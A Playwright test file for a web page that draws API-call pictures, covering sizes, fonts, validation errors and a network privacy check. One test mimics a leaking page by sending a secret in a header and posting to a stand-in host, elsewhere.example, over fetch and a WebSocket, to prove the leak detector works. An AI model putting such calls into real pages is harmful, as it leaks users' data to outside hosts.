import { test, expect } from '@playwright/experimental-ct-react';
import type { Page } from 'playwright/test';
import { AppRoutes } from '../AppRoutes';
import { shot } from '../pictures/kinds/screens/shots.helpers';
import { sampleDeck } from '../test-support/fixtures/screens';
import { stubApi } from '../test-support/stubApi';

interface Fs {
  readFileSync(path: string): Buffer;
}
const fs = (
  globalThis as unknown as { process: { getBuiltinModule(id: 'node:fs'): Fs } }
).process.getBuiltinModule('node:fs');

const TOKEN = 'picture-token';
const ROUTE = `/render/picture#token=${TOKEN}&template=talk&version=0`;
const SESSION = '/api/render/draft%3Atalk%400/session';
const FONT = '/api/render/draft%3Atalk%400/fonts/body.woff2';
const look = {
  ...sampleDeck.look,
  fonts: [{ role: 'body', family: 'Inter', weight: 400, style: 'normal', url: FONT }],
};

const call = {
  method: 'POST',
  path: '/v2/rates',
  request: '{\n  "stay": "harbour-loft",\n  "nights": 3\n}',
  status: 200,
  response: '{\n  "total": 406.00,\n  "currency": "EUR"\n}',
  note: '41 ms',
};

const pictureFile = (overrides: Record<string, unknown> = {}) => ({
  name: 'picture.json',
  mimeType: 'application/json',
  buffer: Buffer.from(
    JSON.stringify({
      kind: 'api',
      slot: 'image',
      surface: 'light',
      data: call,
      look,
      ...overrides,
    }),
  ),
});

async function stubSession(page: Page) {
  await stubApi(page, { [SESSION]: { json: {} } });
  await page.route(`**${FONT}`, (route) => route.fulfill({ status: 404 }));
}

const choose = (page: Page, file: ReturnType<typeof pictureFile>) =>
  page.getByTestId('picture-file').setInputFiles(file);

const settled = (page: Page) => page.getByTestId('picture-page');

test('picture page draws the api sample at the slot size, on the card colour, and removes the token from the address', async ({
  mount,
  page,
}) => {
  await stubSession(page);
  const sessions: (string | undefined)[] = [];
  page.on('request', (request) => {
    if (new URL(request.url()).pathname === SESSION)
      sessions.push(request.headers()['x-render-token']);
  });

  await mount(<AppRoutes />, { hooksConfig: { route: ROUTE } });
  await choose(page, pictureFile());

  await expect(settled(page)).toHaveAttribute('data-settled', 'true');
  await expect(settled(page)).not.toHaveAttribute('data-error', /.*/);
  const picture = page.getByTestId('picture');
  expect(await picture.boundingBox()).toMatchObject({ width: 1680, height: 580 });
  await expect(picture).toContainText('/v2/rates');
  await expect(picture).toContainText('200');
  expect(await picture.evaluate((el) => getComputedStyle(el).backgroundColor)).toBe(
    'rgb(255, 255, 255)',
  );
  expect(sessions).toEqual([TOKEN]);
  expect(await page.evaluate(() => window.location.hash)).toBe('');
});

for (const [slot, width, height] of [
  ['image', 1680, 580],
  ['image-points', 936, 580],
  ['image-right', 856, 840],
  ['column', 820, 620],
] as const) {
  test(`picture page draws the ${slot} slot at exactly ${width} by ${height}`, async ({
    mount,
    page,
  }) => {
    await stubSession(page);
    await mount(<AppRoutes />, { hooksConfig: { route: ROUTE } });
    await choose(page, pictureFile({ slot }));

    await expect(settled(page)).toHaveAttribute('data-settled', 'true');
    expect(await page.getByTestId('picture').boundingBox()).toMatchObject({ width, height });
  });
}

test('picture page draws on the dark surface with the dark card colour', async ({
  mount,
  page,
}) => {
  await stubSession(page);
  await mount(<AppRoutes />, { hooksConfig: { route: ROUTE } });
  await choose(page, pictureFile({ surface: 'dark' }));

  await expect(settled(page)).toHaveAttribute('data-settled', 'true');
  await expect(settled(page)).not.toHaveAttribute('data-error', /.*/);
  const picture = page.getByTestId('picture');
  await expect(picture).toHaveAttribute('data-surface', 'dark');
  expect(await picture.evaluate((el) => getComputedStyle(el).backgroundColor)).not.toBe(
    'rgb(255, 255, 255)',
  );
});

// Every request the page makes, with its whole address, headers and body, and every web socket it opens, from the moment
// it is called.
type Seen = {
  method: string;
  url: string;
  body: string;
  headers: string;
  bytes: Buffer | null;
};
function recordRequests(page: Page): { requests: Seen[]; sockets: string[] } {
  const requests: Seen[] = [];
  const sockets: string[] = [];
  page.on('request', (request) =>
    requests.push({
      method: request.method(),
      url: request.url(),
      body: request.postData() ?? '',
      headers: JSON.stringify(request.headers()),
      bytes: request.postDataBuffer(),
    }),
  );
  page.on('websocket', (socket) => sockets.push(socket.url()));
  return { requests, sockets };
}

const SECRET_PATH = '/v9/ledger-zebra-7741';
const SECRET_BODY = '{\n  "token": "quartz-secret-3391"\n}';
const IMAGE_FILE = 'src/test-support/fixtures/sample-image.png';

// What the page may send: the session (a POST with no body), the template's fonts and the app's own files, all on the
// page's own host with no query. Anything else is named, and so is anything that carries the data, in an address, a
// header or a body, or the image's bytes.
function leaksIn(
  seen: { requests: Seen[]; sockets: string[] },
  origin: string,
  secrets: string[],
  image: Buffer,
): string[] {
  const leaks: string[] = [];
  for (const socket of seen.sockets) leaks.push(`web socket ${socket}`);
  for (const request of seen.requests) {
    const url = new URL(request.url);
    const line = `${request.method} ${request.url} ${request.body}`;
    const session = request.method === 'POST' && url.pathname === SESSION && url.search === '';
    const font = request.method === 'GET' && url.pathname === FONT && url.search === '';
    // The app's own files, loaded on demand: no query, no body.
    const bundle =
      request.method === 'GET' &&
      !url.pathname.startsWith('/api/') &&
      !url.pathname.startsWith('/hubs/') &&
      request.body === '';
    if (url.origin !== origin) leaks.push(`other host: ${line}`);
    else if (!((session && request.body === '') || font || bundle))
      leaks.push(`unexpected: ${line}`);
    const text = decodeURIComponent(`${request.url} ${request.body} ${request.headers}`);
    for (const secret of secrets)
      if (text.includes(secret)) leaks.push(`carries ${secret}: ${line}`);
    if (request.bytes !== null && request.bytes.includes(image.subarray(0, 64)))
      leaks.push(`carries the image: ${line}`);
  }
  return leaks;
}

const SECRETS = ['ledger-zebra-7741', 'quartz-secret-3391'];
const nextFrames = (page: Page) =>
  page.evaluate(async () => {
    for (let frame = 0; frame < 3; frame++) await new Promise((r) => requestAnimationFrame(r));
  });

test('picture page sends nothing but the session and the template fonts, and nothing of the data or the image', async ({
  mount,
  page,
}) => {
  await stubSession(page);
  await mount(<AppRoutes />, { hooksConfig: { route: ROUTE } });
  const seen = recordRequests(page);
  await page.getByTestId('picture-images').setInputFiles(IMAGE_FILE);
  await choose(
    page,
    pictureFile({
      data: { ...call, path: SECRET_PATH, response: SECRET_BODY, note: 'sample-image.png' },
    }),
  );

  await expect(settled(page)).toHaveAttribute('data-settled', 'true');
  await expect(settled(page)).not.toHaveAttribute('data-error', /.*/);
  // Anything sent after it said settled is looked at too.
  await nextFrames(page);
  const origin = new URL(page.url()).origin;
  expect(leaksIn(seen, origin, SECRETS, fs.readFileSync(IMAGE_FILE))).toEqual([]);
  // The session and the fonts were asked for, so the check above looked at something.
  expect(seen.requests.some((request) => new URL(request.url).pathname === SESSION)).toBe(true);
  expect(seen.requests.some((request) => new URL(request.url).pathname === FONT)).toBe(true);
});

test('the privacy check names a leak in a header, to another host, in a web socket and after settled', async ({
  mount,
  page,
}) => {
  await stubSession(page);
  await page.route('https://elsewhere.example/**', (route) => route.abort());
  await mount(<AppRoutes />, { hooksConfig: { route: ROUTE } });
  const seen = recordRequests(page);
  await choose(page, pictureFile({ data: { ...call, path: SECRET_PATH } }));
  await expect(settled(page)).toHaveAttribute('data-settled', 'true');
  // What a page that leaked would do, after it said settled. The socket event is waited for itself, not for time.
  const socket = page.waitForEvent('websocket');
  await page.evaluate(() => {
    void fetch('/api/render/draft%3Atalk%400/session', {
      method: 'POST',
      headers: { 'X-Debug': 'ledger-zebra-7741' },
    }).catch(() => undefined);
    void fetch('https://elsewhere.example/collect', { method: 'POST', body: 'hello' }).catch(
      () => undefined,
    );
    new WebSocket('wss://elsewhere.example/live').addEventListener('error', () => undefined);
  });
  await socket;
  await nextFrames(page);

  const leaks = leaksIn(seen, new URL(page.url()).origin, SECRETS, Buffer.from([]));
  expect(leaks.some((leak) => leak.startsWith('carries ledger-zebra-7741'))).toBe(true);
  expect(
    leaks.some((leak) => leak.startsWith('other host: POST https://elsewhere.example/collect')),
  ).toBe(true);
  expect(leaks.some((leak) => leak.startsWith('web socket wss://elsewhere.example/live'))).toBe(
    true,
  );
});

test('picture page ends with the reason when its drawing throws while it renders', async ({
  mount,
  page,
}) => {
  await stubSession(page);
  await mount(<AppRoutes />, { hooksConfig: { route: ROUTE } });
  await choose(page, pictureFile({ look: { ...look, palette: undefined } }));

  await expect(settled(page)).toHaveAttribute('data-settled', 'true');
  await expect(settled(page)).toHaveAttribute('data-error', /^Rendering failed: .+/);
  await expect(page.getByTestId('picture-error')).toContainText('Rendering failed: ');
});

test('picture page holds back settled until a slow drawing in the picture is done', async ({
  mount,
  page,
}) => {
  await stubSession(page);
  await page.evaluate(() => {
    const FRAMES = 60;
    const seen = new Set<Element>();
    const atSettled: string[] = [];
    (window as unknown as { atSettled: string[] }).atSettled = atSettled;
    new MutationObserver(() => {
      const picture = document.querySelector('[data-testid="picture"]');
      if (picture !== null && !seen.has(picture)) {
        seen.add(picture);
        const drawing = document.createElement('div');
        drawing.setAttribute('data-testid', 'slow-drawing');
        drawing.setAttribute('data-drawing', 'pending');
        picture.append(drawing);
        let left = FRAMES;
        const tick = () => {
          if (--left > 0) requestAnimationFrame(tick);
          else drawing.setAttribute('data-drawing', 'done');
        };
        requestAnimationFrame(tick);
      }
      if (document.querySelector('[data-testid="picture-page"]')?.getAttribute('data-settled'))
        atSettled.push(
          document.querySelector('[data-testid="slow-drawing"]')?.getAttribute('data-drawing') ??
            'none',
        );
    }).observe(document, { subtree: true, childList: true, attributes: true });
  });
  await mount(<AppRoutes />, { hooksConfig: { route: ROUTE } });
  await choose(page, pictureFile());

  await expect(settled(page)).toHaveAttribute('data-settled', 'true');
  await expect(page.getByTestId('slow-drawing')).toHaveAttribute('data-drawing', 'done');
  const states = await page.evaluate(
    () => (window as unknown as { atSettled: string[] }).atSettled,
  );
  expect(states.length).toBeGreaterThan(0);
  expect([...new Set(states)]).toEqual(['done']);
});

test('picture page does not draw until the template font is there', async ({ mount, page }) => {
  await stubApi(page, { [SESSION]: { json: {} } });
  let release = () => {};
  const gate = new Promise<void>((resolve) => (release = resolve));
  await page.route(`**${FONT}`, async (route) => {
    await gate;
    await route.fulfill({ status: 404 });
  });
  await mount(<AppRoutes />, { hooksConfig: { route: ROUTE } });
  const asked = page.waitForRequest(`**${FONT}`);
  await choose(page, pictureFile());
  await asked;

  // The font is asked for and held back: nothing is drawn, and the page is not settled.
  await expect(page.getByTestId('picture')).toHaveCount(0);
  await expect(settled(page)).not.toHaveAttribute('data-settled', 'true');
  release();

  await expect(settled(page)).toHaveAttribute('data-settled', 'true');
  await expect(page.getByTestId('picture')).toHaveCount(1);
});

test('picture page draws when the template font fails', async ({ mount, page }) => {
  await stubApi(page, { [SESSION]: { json: {} } });
  await page.route(`**${FONT}`, (route) => route.abort());
  await mount(<AppRoutes />, { hooksConfig: { route: ROUTE } });
  await choose(page, pictureFile());

  await expect(settled(page)).toHaveAttribute('data-settled', 'true');
  await expect(settled(page)).not.toHaveAttribute('data-error', /.*/);
  await expect(page.getByTestId('picture')).toHaveCount(1);
});

test('picture page says when there is no token', async ({ mount, page }) => {
  await mount(<AppRoutes />, { hooksConfig: { route: '/render/picture' } });

  await expect(settled(page)).toHaveAttribute('data-settled', 'true');
  await expect(settled(page)).toHaveAttribute('data-error', 'Render token missing');
  await expect(page.getByTestId('picture-error')).toHaveText('Render token missing');
});

test('picture page says when the file is not JSON', async ({ mount, page }) => {
  await stubSession(page);
  await mount(<AppRoutes />, { hooksConfig: { route: ROUTE } });
  await choose(page, { ...pictureFile(), buffer: Buffer.from('{ not json') });

  await expect(settled(page)).toHaveAttribute('data-error', 'The picture file is not JSON');
  await expect(page.getByTestId('picture')).toHaveCount(0);
});

test('picture page says which of kind, slot and surface it does not know, all at once', async ({
  mount,
  page,
}) => {
  await stubSession(page);
  await mount(<AppRoutes />, { hooksConfig: { route: ROUTE } });
  await choose(page, pictureFile({ kind: 'pie', slot: 'banner', surface: 'sepia', data: {} }));

  await expect(settled(page)).toHaveAttribute(
    'data-error',
    [
      'kind: no picture called "pie"',
      'slot: use one of image, image-points, image-right, column',
      'surface: use "light" or "dark"',
    ].join('\n'),
  );
  await expect(page.getByTestId('picture')).toHaveCount(0);
});

test('picture page reports an unknown key in the data with its full path', async ({
  mount,
  page,
}) => {
  await stubSession(page);
  await mount(<AppRoutes />, { hooksConfig: { route: ROUTE } });
  await choose(page, pictureFile({ data: { ...call, header: 'x' } }));

  await expect(settled(page)).toHaveAttribute('data-error', 'data.header: unknown field');
});

test('picture page shows three data errors at once', async ({ mount, page }) => {
  await stubSession(page);
  await mount(<AppRoutes />, { hooksConfig: { route: ROUTE } });
  await choose(page, pictureFile({ data: { ...call, method: 'TRACE', path: ' ', status: 99 } }));

  const expected = [
    "data.method: expected one of 'GET', 'POST', 'PUT', 'PATCH', 'DELETE' (got 'TRACE')",
    'data.path: must not be empty',
    'data.status: at least 100',
  ];
  await expect(settled(page)).toHaveAttribute('data-error', expected.join('\n'));
  await expect(page.getByTestId('picture-error')).toHaveText(expected.join('\n'));
});

test('picture page refuses a request with GET', async ({ mount, page }) => {
  await stubSession(page);
  await mount(<AppRoutes />, { hooksConfig: { route: ROUTE } });
  await choose(page, pictureFile({ data: { ...call, method: 'GET' } }));

  await expect(settled(page)).toHaveAttribute('data-error', 'data.request: not allowed with GET');
});

test('picture page says when an image the data names was not given', async ({ mount, page }) => {
  await stubSession(page);
  await mount(<AppRoutes />, { hooksConfig: { route: ROUTE } });
  await choose(
    page,
    pictureFile({ kind: 'browser', data: { image: 'photo.png', alt: 'A photo' } }),
  );

  await expect(settled(page)).toHaveAttribute('data-error', 'images: "photo.png" was not given');
});

test('picture page says when an image cannot be decoded', async ({ mount, page }) => {
  await stubSession(page);
  await mount(<AppRoutes />, { hooksConfig: { route: ROUTE } });
  await page.getByTestId('picture-images').setInputFiles({
    name: 'photo.png',
    mimeType: 'image/png',
    buffer: Buffer.from('this is not a picture'),
  });
  await choose(
    page,
    pictureFile({ kind: 'browser', data: { image: 'photo.png', alt: 'A photo' } }),
  );

  await expect(settled(page)).toHaveAttribute('data-error', `images: "photo.png" can't be read`);
});

test('picture page draws with an image the agent gave beside the file', async ({ mount, page }) => {
  await stubSession(page);
  await mount(<AppRoutes />, { hooksConfig: { route: ROUTE } });
  // A browser picture refuses a screenshot under 160 px on a side, so the image is a drawn one of 400 by 300.
  await page
    .getByTestId('picture-images')
    .setInputFiles(await shot(page, 'grid', 400, 300, 'sample-image.png'));
  await choose(
    page,
    pictureFile({ kind: 'browser', data: { image: 'sample-image.png', alt: 'A photo' } }),
  );

  await expect(settled(page)).toHaveAttribute('data-settled', 'true');
  await expect(settled(page)).not.toHaveAttribute('data-error', /.*/);
  await expect(page.getByTestId('picture')).toHaveCount(1);
});

test('picture page refuses text that does not fit, with the sentence naming it', async ({
  mount,
  page,
}) => {
  await stubSession(page);
  await mount(<AppRoutes />, { hooksConfig: { route: ROUTE } });
  const response = Array.from({ length: 24 }, (_, line) => `row ${line}: value`).join('\n');
  await choose(page, pictureFile({ data: { ...call, response } }));

  await expect(settled(page)).toHaveAttribute('data-settled', 'true');
  await expect(settled(page)).toHaveAttribute(
    'data-error',
    `Too much for this picture: "row 14: value" doesn't fit. Use fewer or shorter entries, or a larger slot.`,
  );
});

test('picture page shows only the second file when it is chosen while the first is still drawing', async ({
  mount,
  page,
}) => {
  await stubApi(page, {});
  await page.route(`**${FONT}`, (route) => route.fulfill({ status: 404 }));
  let release!: () => void;
  const held = new Promise<void>((resolve) => (release = resolve));
  await page.route(`**${SESSION}`, async (route) => {
    await held;
    await route.fulfill({ json: {} });
  });
  await mount(<AppRoutes />, { hooksConfig: { route: ROUTE } });
  // Every text a picture ever shows, from the moment it is in the page.
  await page.evaluate(() => {
    const shown: string[] = [];
    (window as unknown as { shown: string[] }).shown = shown;
    new MutationObserver(() => {
      const text = document.querySelector('[data-testid="picture"]')?.textContent ?? '';
      if (text !== '' && !shown.includes(text)) shown.push(text);
    }).observe(document, { subtree: true, childList: true, characterData: true });
  });

  await choose(page, pictureFile({ data: { ...call, path: '/first' } }));
  await choose(page, pictureFile({ data: { ...call, path: '/second' } }));
  release();

  await expect(settled(page)).toHaveAttribute('data-settled', 'true');
  await expect(page.getByTestId('picture')).toContainText('/second');
  const shown = await page.evaluate(() => (window as unknown as { shown: string[] }).shown);
  expect(shown.filter((text) => text.includes('/first'))).toEqual([]);
  expect(shown.filter((text) => text.includes('/second'))).not.toEqual([]);
});

// A built-in template has no fonts of its own in the look: tokens.css declares them and a face downloads only when text
// first uses it. The page asks for the body, heading and code families in the weights drawings use before it draws.
// Built font files carry a hash in their names, so the routes name the family, script and weight.
const builtIn = { ...sampleDeck.look, fonts: [] };
for (const [name, file] of [
  ['body', 'inter-latin-600-normal'],
  ['heading', 'plus-jakarta-sans-latin-800-normal'],
  ['code', 'jetbrains-mono-latin-700-normal'],
]) {
  test(`picture page does not draw until the built-in template's ${name} font is there`, async ({
    mount,
    page,
  }) => {
    await stubApi(page, { [SESSION]: { json: {} } });
    let release = () => {};
    const gate = new Promise<void>((resolve) => (release = resolve));
    const held = `**/*${file}*.woff2`;
    await page.route(held, async (route) => {
      await gate;
      await route.continue();
    });
    await mount(<AppRoutes />, { hooksConfig: { route: ROUTE } });
    const asked = page.waitForRequest(held);
    await choose(page, pictureFile({ look: builtIn }));
    await asked;

    // The file was really asked for and is held back: nothing is drawn and the page is not settled.
    await expect(page.getByTestId('picture')).toHaveCount(0);
    await expect(settled(page)).not.toHaveAttribute('data-settled', 'true');
    release();

    await expect(settled(page)).toHaveAttribute('data-settled', 'true');
    await expect(settled(page)).not.toHaveAttribute('data-error', /.*/);
    await expect(page.getByTestId('picture')).toHaveCount(1);
  });
}

test('picture page asks for Latin font files only when the picture is in Latin text', async ({
  mount,
  page,
}) => {
  await stubApi(page, { [SESSION]: { json: {} } });
  const files: string[] = [];
  page.on('request', (request) => {
    const path = new URL(request.url()).pathname;
    if (path.endsWith('.woff2')) files.push(path);
  });
  await mount(<AppRoutes />, { hooksConfig: { route: ROUTE } });
  await choose(page, pictureFile({ look: builtIn }));
  await expect(settled(page)).toHaveAttribute('data-settled', 'true');
  await expect(page.getByTestId('picture')).toHaveCount(1);

  // The fonts the loading asked for were fetched, so the list below looked at something.
  expect(files.some((path) => path.includes('inter-latin-600-normal'))).toBe(true);
  expect(files.filter((path) => /latin-ext|cyrillic|greek|vietnamese/.test(path))).toEqual([]);
});
